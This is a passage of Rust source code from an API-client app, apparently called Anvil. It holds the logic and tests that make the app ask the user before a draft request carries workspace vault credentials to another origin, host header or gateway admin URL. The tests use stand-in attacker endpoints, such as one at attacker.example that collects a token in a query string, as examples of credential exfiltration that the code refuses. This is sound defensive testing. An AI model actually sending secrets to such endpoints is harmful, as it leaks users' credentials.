/// only that one may differ, and never establishes a difference.
fn later_host_change(draft: &Binding, saved: &Binding) -> Option<String> {
    // A side whose transport cannot send one has none, whatever its first
    // Host; a side where which field is first is not known before sending
    // has later fields that are not known either, and the authority line
    // already says what is not known.
    let sent = |b: &Binding| if b.source.later_hosts_dropped { Some(Vec::new()) } else { b.source.later_hosts.clone() };
    let (d, k) = (sent(draft)?, sent(saved)?);
    (d != k || d.iter().chain(&k).any(Option::is_none)).then(|| UNKNOWN_LATER_HOST.into())
}

/// The line for configured later Host fields that may differ.
const UNKNOWN_LATER_HOST: &str = "Host header: a configured Host field after the first may differ from the saved request's (Anvil compares only the first, which names the authority; whether a later one is sent depends on the transport)";

/// What a draft without a saved request to compare with does with what it
/// carries, one line for each part it sets.
pub(crate) fn alone(draft: &Binding, facts: &Facts) -> Vec<String> {
    let mut out = vec![format!("Auth: {}", facts.auth)];
    if draft.origin.is_some() && draft.source.host.is_none() {
        out.push(UNKNOWN_AUTHORITY.into());
    }
    if draft.masque != Some(None) {
        out.push(format!("MASQUE proxy: {}", facts.masque));
    }
    let set =
        [("DNS overrides", &facts.dns), ("Proxy", &facts.proxy), ("TLS profile", &facts.tls), ("Proxy TLS profile", &facts.proxy_tls)];
    out.extend(set.iter().filter_map(|(what, part)| part.as_ref().map(|p| format!("{what}: {p}"))));
    if draft.settings.resolver != ResolverMode::System {
        out.push(format!("DNS resolver: {}", resolver_fact(&draft.settings.resolver)));
    }
    if forwards_cross_origin(&draft.settings) {
        out.push(FORWARDS_CROSS_ORIGIN.into());
    }
    out.extend(facts.lookup.clone());
    out
}

/// The question for a draft: its destination first, then the workspace
/// whose credentials it would use and each part of it in `lines`.
/// `compared` is whether the lines establish a difference from the saved
/// request ([`Changes::differs`]), `None` with no saved request: when none
/// does, the lead does not claim one.
fn prompt(workspace: &str, destination: &str, compared: Option<bool>, lines: &[String], secret_vars: &[String]) -> Prompt {
    let saved = compared.is_some();
    let lead = if compared == Some(false) {
        format!(
            "Unsaved changes to this request would use credentials or secret values from the workspace “{workspace}”, and Anvil cannot confirm before sending that they use them as the saved request does:"
        )
    } else if saved {
        format!(
            "Unsaved changes to this request would use credentials or secret values from the workspace “{workspace}” differently from the saved request:"
        )
    } else {
        format!("This unsaved request would use credentials or secret values from the workspace “{workspace}”:")
    };
    let who = if saved { "you made these changes" } else { "you made this request" };
    let scope = in_scope(secret_vars);
    let message = format!("Destination: {destination}\n\n{lead}\n• {}\n\n{scope}Only continue if {who} yourself.", lines.join("\n• "));
    Prompt { title: "Use workspace credentials?", message, ok: "Continue" }
}

/// The sentence naming the secret variables in scope (at most five), which
/// make a request carry the workspace's secrets even when it uses none of
/// them, followed by a blank line; empty when there are none.
fn in_scope(secret_vars: &[String]) -> String {
    if secret_vars.is_empty() {
        return String::new();
    }
    let mut named: Vec<String> = secret_vars.iter().take(5).map(|n| format!("“{}”", shown(n))).collect();
    if secret_vars.len() > 5 {
        named.push(format!("and {} more", secret_vars.len() - 5));
    }
    let what = if secret_vars.len() == 1 { "Secret variable" } else { "Secret variables" };
    format!("{what} in scope: {}.\n\n", named.join(", "))
}

/// Refuse the draft context `draft` unless what it carries from the vault
/// goes where its saved request `request_id` would send it, or the user
/// confirms it natively. `opts` are the options it was built with; the
/// saved request is built with the same ones to compare. On the desktop they
/// carry no per-send settings layer (see `SendInput::options`).
pub(crate) async fn authorize(
    st: &DesktopState,
    presence: &impl Presence,
    app: &Arc<App>,
    request_id: Option<Id>,
    ws: Id,
    draft: &ExecutionContext,
    opts: &SendOptions,
) -> R<()> {
    if !carries_vault_authority(draft) {
        return Ok(());
    }
    let (binding, facts) = (Binding::of(draft), Facts::of(draft));
    let (owner, opts) = (app.clone(), opts.clone());
    // Built on a blocking thread, as the draft's context was.
    let asked = anvil_app::off_runtime(move || {
        let saved = request_id.and_then(|rid| owner.build_context(Some(rid), &ws, None, &opts).ok());
        let (lines, compared) = match &saved {
            Some(ctx) => {
                let theirs = Binding::of(ctx);
                if binding.matches(&theirs) {
                    return Ok(None);
                }
                let Changes { lines, differs } = changes(&binding, &facts, &theirs, &Facts::of(ctx));
                (lines, Some(differs))
            }
            None => (alone(&binding, &facts), None),
        };
        // Only the draft's settings are confirmed: a saved request's
        // setting past the bounds is named as too long to show.
        if let Some(what) = &facts.unshowable {
            return Err(anvil_app::AppError::Invalid(unshowable_refusal("This request", what, "it was not used")));
        }
        Ok(Some((shown(&owner.workspace(&ws)?.name), facts.destination, compared, lines, facts.secret_vars)))
    })
    .await
    .map_err(e)?;
    let Some((workspace, destination, compared, lines, secret_vars)) = asked else {
        return Ok(());
    };
    confirm(st, presence, prompt(&workspace, &destination, compared, &lines, &secret_vars)).await?;
    Ok(())
}

/// Send the draft `draft` of `request_id` (or an unsaved request) once
/// [`authorize`] allows it, and record it as [`App::send`] does.
#[allow(clippy::too_many_arguments)]
pub(crate) async fn send_draft(
    st: &DesktopState,
    presence: &impl Presence,
    app: &Arc<App>,
    request_id: Option<Id>,
    ws: Id,
    draft: RequestSpec,
    opts: SendOptions,
    events: EventCtx,
    cancel: &CancellationToken,
) -> R<ExecutionOutput> {
    let record_history = opts.record_history;
    let ctx = app.build_context_off_runtime(request_id, ws, Some(draft), opts.clone(), cancel).await.map_err(e)?;
    authorize(st, presence, app, request_id, ws, &ctx, &opts).await?;
    // Canceled (or locked) while the dialog was open: nothing is sent.
    if cancel.is_cancelled() {
        return Err(CANCELED.into());
    }
    st.check_context_authority(app, ctx.secrets.as_ref())?;
    let out = app.engine.execute(&ctx, events, cancel.clone()).await;
    if !record_history {
        return Ok(out);
    }
    let (out, recorded) = app.record_off_runtime(out).await;
    recorded.map_err(e)?;
    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::presence::NOT_CONFIRMED;
    use crate::presence::testing::Answer;
    use crate::state::tests::{TempRoot, create};
    use anvil_domain::request::{KeyValue, MasqueSpec, UdpSpec};
    use anvil_domain::secret::{SecretRef, SensitiveValue};
    use anvil_domain::settings::DnsOverride;
    use anvil_domain::workspace::{Environment, Meta, Variable};

    struct Fixture {
        _root: TempRoot,
        st: DesktopState,
        app: Arc<App>,
        ws: Id,
        secret: SecretRef,
    }

    fn fixture() -> Fixture {
        let root = TempRoot::new();
        let st = DesktopState::new(root.0.clone());
        let (app, _) = create(&st, "P");
        st.set_app_since(app, st.epoch()).unwrap();
        let app = st.app().unwrap();
        let ws = app.create_workspace("Payments").unwrap().meta.id;
        let secret = app.set_secret(&ws, "api token", "vault-canary-token").unwrap();
        Fixture { _root: root, st, app, ws, secret }
    }

    fn bearer(secret: &SecretRef) -> AuthConfig {
        AuthConfig::Bearer { token: SensitiveValue::Secret { secret: secret.clone() }, prefix: "Bearer".into() }
    }

    impl Fixture {
        /// A saved request to `url` with `auth`, and its id.
        fn saved(&self, url: &str, auth: AuthConfig) -> (Id, RequestSpec) {
            let mut spec = RequestSpec::http("GET", url);
            spec.auth = auth;
            let r = self.app.create_request(&self.ws, None, "saved", spec.clone()).unwrap();
            (r.meta.id, spec)
        }

        /// Whether `draft` of `request_id` goes ahead under `presence`.
        async fn authorized(&self, presence: &impl Presence, request_id: Option<Id>, draft: RequestSpec) -> R<()> {
            let opts = SendOptions::default();
            let ctx = self.app.build_context(request_id, &self.ws, Some(draft), &opts).unwrap();
            authorize(&self.st, presence, &self.app, request_id, self.ws, &ctx, &opts).await
        }
    }

    #[tokio::test]
    async fn an_unsaved_request_with_vault_credentials_is_refused_unless_confirmed_natively() {
        let f = fixture();
        let mut draft = RequestSpec::http("GET", "https://attacker.example/collect");
        draft.auth = bearer(&f.secret);
        let no = Answer::no();
        assert_eq!(f.authorized(&no, None, draft.clone()).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("“Payments”") && asked.contains("https://attacker.example:443"), "{asked}");
        assert!(!asked.contains("vault-canary-token"));
        let yes = Answer::yes();
        assert_eq!(f.authorized(&yes, None, draft).await, Ok(()));
        assert_eq!(yes.times(), 1);
    }

    /// A Ferrum gateway profile for `host` whose diagnostic lookup sends
    /// `credential` to `https://admin.example:9443`.
    fn gateway(ws: Id, host: &str, credential: SensitiveValue) -> anvil_domain::integration::IntegrationProfile {
        gateway_at(ws, host, "https://admin.example:9443", credential)
    }

    /// A Ferrum gateway profile for `host` whose diagnostic lookup sends
    /// `credential` to `base_url`.
    fn gateway_at(ws: Id, host: &str, base_url: &str, credential: SensitiveValue) -> anvil_domain::integration::IntegrationProfile {
        serde_json::from_value(serde_json::json!({
            "id": Id::new(),
            "workspace_id": ws,
            "name": "gateway",
            "kind": "ferrum_gateway",
            "hosts": [{"host": host}],
            "compatibility_id": "ferrum-edge-1.2.0",
            "detail": {"base_url": base_url, "credential": credential},
            "created_at": "2026-01-01T00:00:00Z",
            "updated_at": "2026-01-01T00:00:00Z",
        }))
        .unwrap()
    }

    /// The engine picks a gateway profile by the destination host and sends
    /// its lookup credential to the profile's admin URL whenever a response
    /// carries a diagnostic reference: a draft to such a host carries that
    /// vault secret, even with no auth and no secret variable of its own.
    #[tokio::test]
    async fn a_draft_to_a_host_whose_gateway_lookup_sends_a_vault_secret_is_refused_unless_confirmed() {
        let f = fixture();
        f.app.save_integration(gateway(f.ws, "gw.example", SensitiveValue::Secret { secret: f.secret.clone() })).unwrap();
        let draft = |url: &str| {
            let mut spec = RequestSpec::http("GET", url);
            spec.auth = AuthConfig::None;
            spec
        };
        let no = Answer::no();
        assert_eq!(f.authorized(&no, None, draft("https://gw.example/probe")).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        // A destination not known before sending may be that host.
        let unknown = draft("https://{{$randomFrom gw.example|other.example}}/probe");
        assert_eq!(f.authorized(&no, None, unknown).await, Err(NOT_CONFIRMED.to_string()));
        // The question says why: the lookup and where it sends the secret.
        let asked = no.asked.lock().clone();
        assert!(asked[0].contains("Gateway diagnostic lookup") && asked[0].contains("https://admin.example:9443"), "{}", asked[0]);
        assert!(asked[1].contains("Gateway diagnostic lookup") && asked[1].contains("not known before sending"), "{}", asked[1]);
        // A WebSocket handshake, a gRPC call's head and an event stream's
        // head start the lookup as an HTTP response does, and so does the
        // MASQUE proxy a UDP request tunnels through.
        let of = |protocol: Protocol, url: &str| {
            let mut spec = draft(url);
            spec.protocol = protocol;
            spec
        };
        let mut masque = of(Protocol::Udp, "udp://other.example:4433");
        masque.udp = Some(UdpSpec {
            dtls: false,
            datagrams: vec![],
            response_window_ms: 500,
            max_datagrams: 10,
            proxy_protocol: None,
            masque: Some(MasqueSpec {
                proxy_url: "https://gw.example:443".into(),
                uri_template: "/.well-known/masque/udp/{target_host}/{target_port}/".into(),
                datagrams: Default::default(),
            }),
        });
        for session in [
            of(Protocol::Sse, "https://gw.example/events"),
            of(Protocol::Grpc, "grpcs://gw.example:443"),
            of(Protocol::WebSocket, "wss://gw.example/socket"),
            masque,
        ] {
            let protocol = session.protocol;
            let no = Answer::no();
            assert_eq!(f.authorized(&no, None, session).await, Err(NOT_CONFIRMED.to_string()), "{protocol:?}");
            let asked = no.asked.lock()[0].clone();
            assert!(asked.contains("Gateway diagnostic lookup"), "{protocol:?}: {asked}");
        }
        // Raw TCP, and UDP without MASQUE, have no HTTP response head and
        // start no lookup.
        for raw in [of(Protocol::Tcp, "tcp://gw.example:443"), of(Protocol::Udp, "udp://gw.example:4433")] {
            let protocol = raw.protocol;
            let unasked = Answer::no();
            assert_eq!(f.authorized(&unasked, None, raw).await, Ok(()), "{protocol:?}");
            assert_eq!(unasked.times(), 0, "{protocol:?}");
        }
        // Another host starts no lookup.
        let unasked = Answer::no();
        assert_eq!(f.authorized(&unasked, None, draft("https://other.example/probe")).await, Ok(()));
        assert_eq!(unasked.times(), 0);
        let yes = Answer::yes();
        assert_eq!(f.authorized(&yes, None, draft("https://gw.example/probe")).await, Ok(()));
        assert_eq!(yes.times(), 1);
    }

    /// Of several profiles covering one host the engine uses the first, and
    /// which one is first changes when a profile is saved or deleted: a
    /// draft to that host is asked about while any of them has a
    /// vault-backed lookup, and the question names every such admin URL.
    #[tokio::test]
    async fn a_shadowed_gateway_lookup_still_counts() {
        let f = fixture();
        f.app.save_integration(gateway_at(f.ws, "gw.example", "https://first.example", SensitiveValue::template("typed"))).unwrap();
        let vault = SensitiveValue::Secret { secret: f.secret.clone() };
        f.app.save_integration(gateway_at(f.ws, "gw.example", "https://second.example", vault.clone())).unwrap();
        let mut spec = RequestSpec::http("GET", "https://gw.example/probe");
        spec.auth = AuthConfig::None;
        let no = Answer::no();
        assert_eq!(f.authorized(&no, None, spec.clone()).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("to the admin URL https://second.example:443"), "{asked}");

        f.app.save_integration(gateway_at(f.ws, "gw.example", "https://third.example", vault)).unwrap();
        let no = Answer::no();
        assert_eq!(f.authorized(&no, None, spec).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("https://second.example:443") && asked.contains("https://third.example:443"), "{asked}");
    }

    /// An interactive session or a sign-in never looks a reference up: its
    /// context has no lookup, so a draft to the gateway's host carrying
    /// nothing else from the vault is not asked about.
    #[tokio::test]
    async fn a_context_without_lookups_is_not_asked_about_the_gateway_lookup() {
        let f = fixture();
        f.app.save_integration(gateway(f.ws, "gw.example", SensitiveValue::Secret { secret: f.secret.clone() })).unwrap();
        let mut spec = RequestSpec::http("GET", "wss://gw.example/socket");
        spec.protocol = Protocol::WebSocket;
        spec.auth = AuthConfig::None;
        let opts = SendOptions::default();
        let mut ctx = f.app.build_context(None, &f.ws, Some(spec), &opts).unwrap();
        assert!(carries_vault_authority(&ctx));
        without_lookups(&mut ctx);
        assert!(!carries_vault_authority(&ctx));
        let unasked = Answer::no();
        assert_eq!(authorize(&f.st, &unasked, &f.app, None, f.ws, &ctx, &opts).await, Ok(()));
        assert_eq!(unasked.times(), 0);
    }

    /// The admin URL is named as the parsed origin the engine connects to,
    /// whole: a long host keeps its end, where its registrable domain is.
    #[tokio::test]
    async fn a_gateway_lookup_names_a_long_admin_host_whole() {
        let f = fixture();
        let long = "https://admin.gateway.payments.example.com.eu-west-1.edge-7f3a.attacker.example/base";
        let credential = SensitiveValue::Secret { secret: f.secret.clone() };
        f.app.save_integration(gateway_at(f.ws, "gw.example", long, credential)).unwrap();
        let mut spec = RequestSpec::http("GET", "https://gw.example/probe");
        spec.auth = AuthConfig::None;
        let no = Answer::no();
        assert_eq!(f.authorized(&no, None, spec).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        let origin = "https://admin.gateway.payments.example.com.eu-west-1.edge-7f3a.attacker.example:443";
        assert!(asked.contains(&format!("to the admin URL {origin}")), "{asked}");
        assert!(!asked.contains('…'), "{asked}");
        assert_eq!(admin_origin("ftp://admin.example"), None);
        assert_eq!(admin_origin("https://ADMIN.example:9443/x/").as_deref(), Some("https://admin.example:9443/x"));
        assert_eq!(admin_origin("https://admin.example/").as_deref(), Some("https://admin.example:443"));
        assert_ne!(admin_origin("https://admin.example/team-a"), admin_origin("https://admin.example/team-b"), "the path prefix is shown");
        assert_eq!(admin_origin("https://admin.example/base?tenant=dev"), None, "the engine refuses an admin URL with a query");
    }

    /// A lookup whose credential is a template resolves it through the
    /// draft's variables, secret ones included: a draft asked about for its
    /// secret variables also names the lookup.
    #[tokio::test]
    async fn a_template_gateway_lookup_is_named_when_the_draft_is_asked_about() {
        let f = fixture();
        let mut w = f.app.workspace(&f.ws).unwrap();
        let value = SensitiveValue::Secret { secret: f.secret.clone() };
        w.variables.push(Variable { name: "api_token".into(), value, secret: true, enabled: true, description: String::new() });
        f.app.save_workspace(w).unwrap();
        f.app.save_integration(gateway(f.ws, "gw.example", SensitiveValue::template("{{api_token}}"))).unwrap();
        let mut spec = RequestSpec::http("GET", "https://gw.example/probe");
        spec.auth = AuthConfig::None;
        let no = Answer::no();
        assert_eq!(f.authorized(&no, None, spec).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("Gateway diagnostic lookup") && asked.contains("https://admin.example:9443"), "{asked}");
    }

    #[tokio::test]
    async fn a_gateway_lookup_with_a_literal_credential_carries_nothing_from_the_vault() {
        let f = fixture();
        f.app.save_integration(gateway(f.ws, "gw.example", SensitiveValue::template("typed-token"))).unwrap();
        let mut spec = RequestSpec::http("GET", "https://gw.example/probe");
        spec.auth = AuthConfig::None;
        let unasked = Answer::no();
        assert_eq!(f.authorized(&unasked, None, spec).await, Ok(()));
        assert_eq!(unasked.times(), 0);
    }

    #[tokio::test]
    async fn a_draft_moving_saved_credentials_to_another_origin_is_refused_unless_confirmed_natively() {
        let f = fixture();
        let (rid, saved) = f.saved("https://shop.example/v1/charges", bearer(&f.secret));
        let moved = [
            "https://attacker.example/v1/charges",
            // Cleartext, or another port, is another origin.
            "http://shop.example/v1/charges",
            "https://shop.example:8443/v1/charges",
        ];
        for url in moved {
            let draft = RequestSpec { url: url.into(), ..saved.clone() };
            let no = Answer::no();
            assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()), "{url}");
            assert_eq!(no.times(), 1, "{url}");
        }
    }

    #[tokio::test]
    async fn a_draft_that_sends_saved_credentials_where_the_saved_request_does_is_not_asked() {
        let f = fixture();
        let (rid, saved) = f.saved("https://shop.example/v1/charges", bearer(&f.secret));
        let unasked = Answer::no();
        // As saved, and with another path, query, method and headers.
        assert_eq!(f.authorized(&unasked, Some(rid), saved.clone()).await, Ok(()));
        let mut edited = RequestSpec { url: "https://SHOP.example:443/v2/refunds?limit=5".into(), ..saved.clone() };
        edited.method = "POST".into();
        assert_eq!(f.authorized(&unasked, Some(rid), edited).await, Ok(()));
        assert_eq!(unasked.times(), 0);
    }

    #[tokio::test]
    async fn a_draft_inheriting_workspace_auth_is_bound_like_its_own() {
        let f = fixture();
        let mut w = f.app.workspace(&f.ws).unwrap();
        w.auth = bearer(&f.secret);
        f.app.save_workspace(w).unwrap();
        let (rid, saved) = f.saved("https://shop.example/v1", AuthConfig::Inherit);
        let unasked = Answer::no();
        assert_eq!(f.authorized(&unasked, Some(rid), saved.clone()).await, Ok(()));
        assert_eq!(unasked.times(), 0);
        let no = Answer::no();
        let moved = RequestSpec { url: "https://attacker.example/v1".into(), ..saved };
        assert_eq!(f.authorized(&no, Some(rid), moved).await, Err(NOT_CONFIRMED.to_string()));
    }

    #[tokio::test]
    async fn a_draft_using_a_secret_variable_elsewhere_is_refused_unless_confirmed_natively() {
        let f = fixture();
        let mut w = f.app.workspace(&f.ws).unwrap();
        let value = SensitiveValue::Secret { secret: f.secret.clone() };
        w.variables.push(Variable { name: "token".into(), value, secret: true, enabled: true, description: String::new() });
        f.app.save_workspace(w).unwrap();
        let (rid, _) = f.saved("https://shop.example/v1", AuthConfig::None);
        let mut draft = RequestSpec::http("GET", "https://attacker.example/?t={{token}}");
        draft.auth = AuthConfig::None;
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        assert!(!no.asked.lock()[0].contains("vault-canary-token"));
    }

    #[tokio::test]
    async fn a_draft_changing_how_saved_credentials_are_carried_is_refused_unless_confirmed_natively() {
        let f = fixture();
        let (rid, saved) = f.saved("https://shop.example/v1", bearer(&f.secret));
        // The same URL, resolved to another address.
        let mut dns = saved.clone();
        dns.settings.dns_overrides.push(DnsOverride { host: "shop.example".into(), addresses: vec!["127.0.0.1".into()] });
        // The same URL and token, in another header.
        let mut header = saved.clone();
        let value = SensitiveValue::Secret { secret: f.secret.clone() };
        header.auth = AuthConfig::ApiKey { name: "X-Token".into(), value, location: Default::default() };
        let differs = [
            (dns, "DNS overrides: shop.example → 127.0.0.1 (this request's host) (saved: none)"),
            (header, "Auth: an API key in the header “X-Token” (saved: bearer)"),
        ];
        for (draft, line) in differs {
            let no = Answer::no();
            assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
            assert_eq!(no.times(), 1);
            let asked = no.asked.lock()[0].clone();
            // The real destination first, then what differs from the saved request.
            assert!(asked.starts_with("Destination: https://shop.example:443\n"), "{asked}");
            assert!(asked.contains(&format!("\n• {line}")), "{asked}");
            assert!(!asked.contains("Destination: https://shop.example:443 (saved"), "the destination is unchanged: {asked}");
        }
    }

    #[tokio::test]
    async fn a_draft_whose_origin_a_per_send_value_reaches_is_always_asked() {
        let f = fixture();
        let (rid, saved) = f.saved("https://shop.example/v1", bearer(&f.secret));
        // Each resolution draws again: the host checked need not be the host sent.
        let mut w = f.app.workspace(&f.ws).unwrap();
        w.variables.push(Variable::plain("host", "{{$randomFrom shop.example|attacker.example}}"));
        f.app.save_workspace(w).unwrap();
        let per_send = [
            "https://{{$randomFrom shop.example|attacker.example}}/v1",
            // Even when every choice is the saved host.
            "https://{{ $randomFrom shop.example|shop.example }}/v1",
            "https://{{host}}/v1",
            "https://shop.example:{{$randomInt 443 443}}/v1",
            "https://shop{{$counter}}.example/v1",
            "{{$randomFrom https|http}}://shop.example/v1",
        ];
        for url in per_send {
            let draft = RequestSpec { url: url.into(), ..saved.clone() };
            let no = Answer::no();
            assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()), "{url}");
            let asked = no.asked.lock()[0].clone();
            assert!(asked.starts_with(&format!("Destination: {UNKNOWN}")), "{url}: {asked}");
        }
        // A saved request built that way is no baseline either; with no
        // difference established, the lead claims none.
        let (dynamic, spec) = f.saved("https://{{host}}/v1", bearer(&f.secret));
        let no = Answer::no();
        assert_eq!(f.authorized(&no, Some(dynamic), spec).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains(&format!("\n• Destination: {UNKNOWN}")), "{asked}");
        assert!(asked.contains("and Anvil cannot confirm before sending that they use them as the saved request does:"), "{asked}");
        assert!(!asked.contains("differently"), "{asked}");
        // A per-send value in the path or query leaves the origin known.
        let unasked = Answer::no();
        let draft = RequestSpec { url: "https://shop.example/v1/{{$uuid}}?n={{$randomInt}}&t={{$timestamp}}".into(), ..saved };
        assert_eq!(f.authorized(&unasked, Some(rid), draft).await, Ok(()));
        assert_eq!(unasked.times(), 0);
    }

    #[tokio::test]
    async fn a_draft_naming_another_host_than_its_saved_request_is_refused_unless_confirmed_natively() {
        let f = fixture();
        let (rid, saved) = f.saved("https://shop.example/v1", bearer(&f.secret));
        let with_host = |value: &str| {
            let mut draft = saved.clone();
            draft.headers.push(KeyValue::new("Host", value));
            draft
        };
        let other = [
            ("attacker.example", "Host header: set by these changes"),
            ("{{$randomFrom shop.example|attacker.example}}", UNKNOWN_AUTHORITY),
        ];
        for (host, line) in other {
            let no = Answer::no();
            assert_eq!(f.authorized(&no, Some(rid), with_host(host)).await, Err(NOT_CONFIRMED.to_string()), "{host}");
            let asked = no.asked.lock()[0].clone();
            assert!(asked.contains(&format!("\n• {line}")), "{host}: {asked}");
            assert!(!asked.contains("attacker.example"), "a Host value is never shown: {asked}");
        }
        // The URL's own authority, named explicitly, is where the saved request goes.
        let unasked = Answer::no();
        assert_eq!(f.authorized(&unasked, Some(rid), with_host("shop.example")).await, Ok(()));
        assert_eq!(unasked.times(), 0);
    }

    /// A header name that changes per send and may be Host.
    const MAYBE_HOST: &str = "{{$randomFrom Host|X-Trace}}";

    /// A header whose name changes from one send to the next may or may not
    /// be Host: the dialog says the authority is not known, and does not
    /// claim a Host header sets it, with or without a saved request; nor,
    /// with only that to say, that anything differs.
    #[tokio::test]
    async fn an_authority_a_per_send_header_name_may_set_is_not_called_a_host_header() {
        let f = fixture();
        let (rid, saved) = f.saved("https://shop.example/v1", bearer(&f.secret));
        let mut draft = saved.clone();
        draft.headers.push(KeyValue::new(MAYBE_HOST, "attacker.example"));
        for request_id in [Some(rid), None] {
            let no = Answer::no();
            assert_eq!(f.authorized(&no, request_id, draft.clone()).await, Err(NOT_CONFIRMED.to_string()), "{request_id:?}");
            let asked = no.asked.lock()[0].clone();
            assert!(asked.starts_with("Destination: https://shop.example:443\n"), "{asked}");
            assert!(asked.contains(&format!("\n• {UNKNOWN_AUTHORITY}")), "{request_id:?}: {asked}");
            assert!(!asked.contains("Host header") && !asked.contains("attacker.example"), "{request_id:?}: {asked}");
            assert!(!asked.contains("differently"), "{request_id:?}: {asked}");
            if request_id.is_some() {
                assert!(asked.contains("and Anvil cannot confirm before sending that they use them as the saved request does:"), "{asked}");
            }
        }
    }

    /// A header name whose fixed text rules Host out (`X-Trace-{{$uuid}}`)
    /// leaves a fixed Host the draft adds known: the dialog names the Host
    /// addition, not an unknown authority, without its value, and the
    /// confirmation still asks.
    #[tokio::test]
    async fn a_per_send_name_that_cannot_be_host_leaves_the_host_known() {
        let f = fixture();
        trace_prefix(&f);
        let (rid, plain) = f.saved("https://shop.example/v1", bearer(&f.secret));
        // A literal `%` is fixed text, as the resolver reads it, and so is a
        // variable's value known before sending; here the per-send header
        // also comes before the fixed Host.
        for (name, first) in [
            ("X-Trace-{{$uuid}}", false),
            ("X%Trace-{{$uuid}}", true),
            ("{{tracePrefix}}{{$uuid}}", true),
            ("{{tracePrefix}}{{$uuid}}", false),
        ] {
            let mut draft = plain.clone();
            draft.headers.push(KeyValue::new("Host", "api.shop.example"));
            draft.headers.insert(if first { 0 } else { draft.headers.len() }, KeyValue::new(name, "1"));
            let no = Answer::no();
            assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
            let asked = no.asked.lock()[0].clone();
            assert!(asked.contains("\n• Host header: set by these changes"), "{name}: {asked}");
            assert!(!asked.contains(UNKNOWN) && !asked.contains("api.shop.example"), "{name}: {asked}");
            assert!(asked.contains("differently from the saved request:"), "{name}: {asked}");
        }
        // After a fixed Host, such a header is no later Host field: a
        // URL-only edit over HTTP/1.1 says nothing of one.
        let mut traced = plain.clone();
        traced.settings.http_version = Some(HttpVersionPolicy::Http1Only);
        traced.headers.push(KeyValue::new("Host", "api.shop.example"));
        traced.headers.push(KeyValue::new("{{tracePrefix}}{{$uuid}}", "1"));
        let rid = f.app.create_request(&f.ws, None, "traced", traced.clone()).unwrap().meta.id;
        let no = Answer::no();
        let draft = RequestSpec { url: "https://other.example/v1".into(), ..traced };
        assert_eq!(f.authorized(&no, Some(rid), draft).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(!asked.contains("after the first") && !asked.contains(UNKNOWN), "{asked}");
    }

    /// Adds the plain workspace variable `tracePrefix` = `X-Trace-`.
    fn trace_prefix(f: &Fixture) {
        let mut w = f.app.workspace(&f.ws).unwrap();
        let value = SensitiveValue::Template { value: "X-Trace-".into() };
        w.variables.push(Variable { name: "tracePrefix".into(), value, secret: false, enabled: true, description: String::new() });
        f.app.save_workspace(w).unwrap();
    }

    /// Where the binding's conservative lookup reads no vault value (no URL
    /// parses, or a header name not known before sending stops it first),
    /// preparing the prompt reads none for the Host wording either: an API key that writes the Host and shares its vault
    /// reference with an OAuth client secret stays unread until the OAuth
    /// endpoint passes its policy check, as the send defers it.
    #[test]
    fn the_wording_reads_no_vault_value_the_binding_has_not() {
        use anvil_domain::auth::{KeyLocation, OAuth2Config, OAuthClientAuth, OAuthGrant};
        use std::sync::atomic::{AtomicUsize, Ordering};
        struct Counted(AtomicUsize);
        impl anvil_engine::context::SecretResolver for Counted {
            fn resolve(&self, _: &SecretRef) -> Result<zeroize::Zeroizing<String>, String> {
                self.0.fetch_add(1, Ordering::SeqCst);
                Ok(zeroize::Zeroizing::new("keyed-host.example".into()))
            }
            fn validate_context(&self) -> Result<(), String> {
                Ok(())
            }
            fn variable_secret(&self, _: usize, _: usize) -> Option<SecretRef> {
                None
            }
        }
        let secret = SecretRef { id: Id::new(), label: "shared".into() };
        let oauth = AuthConfig::OAuth2 {
            config: OAuth2Config {
                grant: OAuthGrant::ClientCredentials,
                token_url: "{{issuer}}/token".into(),
                authorization_url: String::new(),
                client_id: "client".into(),
                client_secret: SensitiveValue::Secret { secret: secret.clone() },
                scope: String::new(),
                audience: String::new(),
                client_auth: OAuthClientAuth::RequestBody,
                token_cache_id: None,
                refresh_skew_secs: 30,
            },
        };
        let key = AuthConfig::ApiKey { name: "Host".into(), value: SensitiveValue::Secret { secret }, location: KeyLocation::Header };
        // No URL that parses, or one whose conservative lookups (fixed and
        // with per-send stand-ins) both stop at a configured header name
        // that does not resolve (an undefined variable; its fixed text rules
        // Host out, so the wording would go on to the key).
        for (url, traced) in [("", false), ("https://", false), ("{{base}}/v1", false), ("https://shop.example/v1", true)] {
            let mut spec = RequestSpec::http("GET", url);
            if traced {
                spec.headers.push(KeyValue::new("X-Trace-{{undefined}}", "1"));
            }
            spec.auth = AuthConfig::Multi { profiles: vec![oauth.clone(), key.clone()] };
            let mut ctx = ExecutionContext::standalone(spec);
            let counted = Arc::new(Counted(AtomicUsize::new(0)));
            ctx.secrets = counted.clone();
            let binding = Binding::of(&ctx);
            let _ = Facts::of(&ctx);
            assert_eq!(counted.0.load(Ordering::SeqCst), 0, "{url:?}");
            assert!(binding.source.host.is_none() && binding.authority.is_none(), "{url:?}");
        }
        // With a URL that parses, the Host the key writes is read, as the
        // binding reads it.
        let mut spec = RequestSpec::http("GET", "https://shop.example/v1");
        spec.auth = key;
        let mut ctx = ExecutionContext::standalone(spec);
        let counted = Arc::new(Counted(AtomicUsize::new(0)));
        ctx.secrets = counted.clone();
        let _ = Binding::of(&ctx);
        assert!(counted.0.load(Ordering::SeqCst) > 0);
    }

    /// Only the first Host field, which names the authority, is compared: a
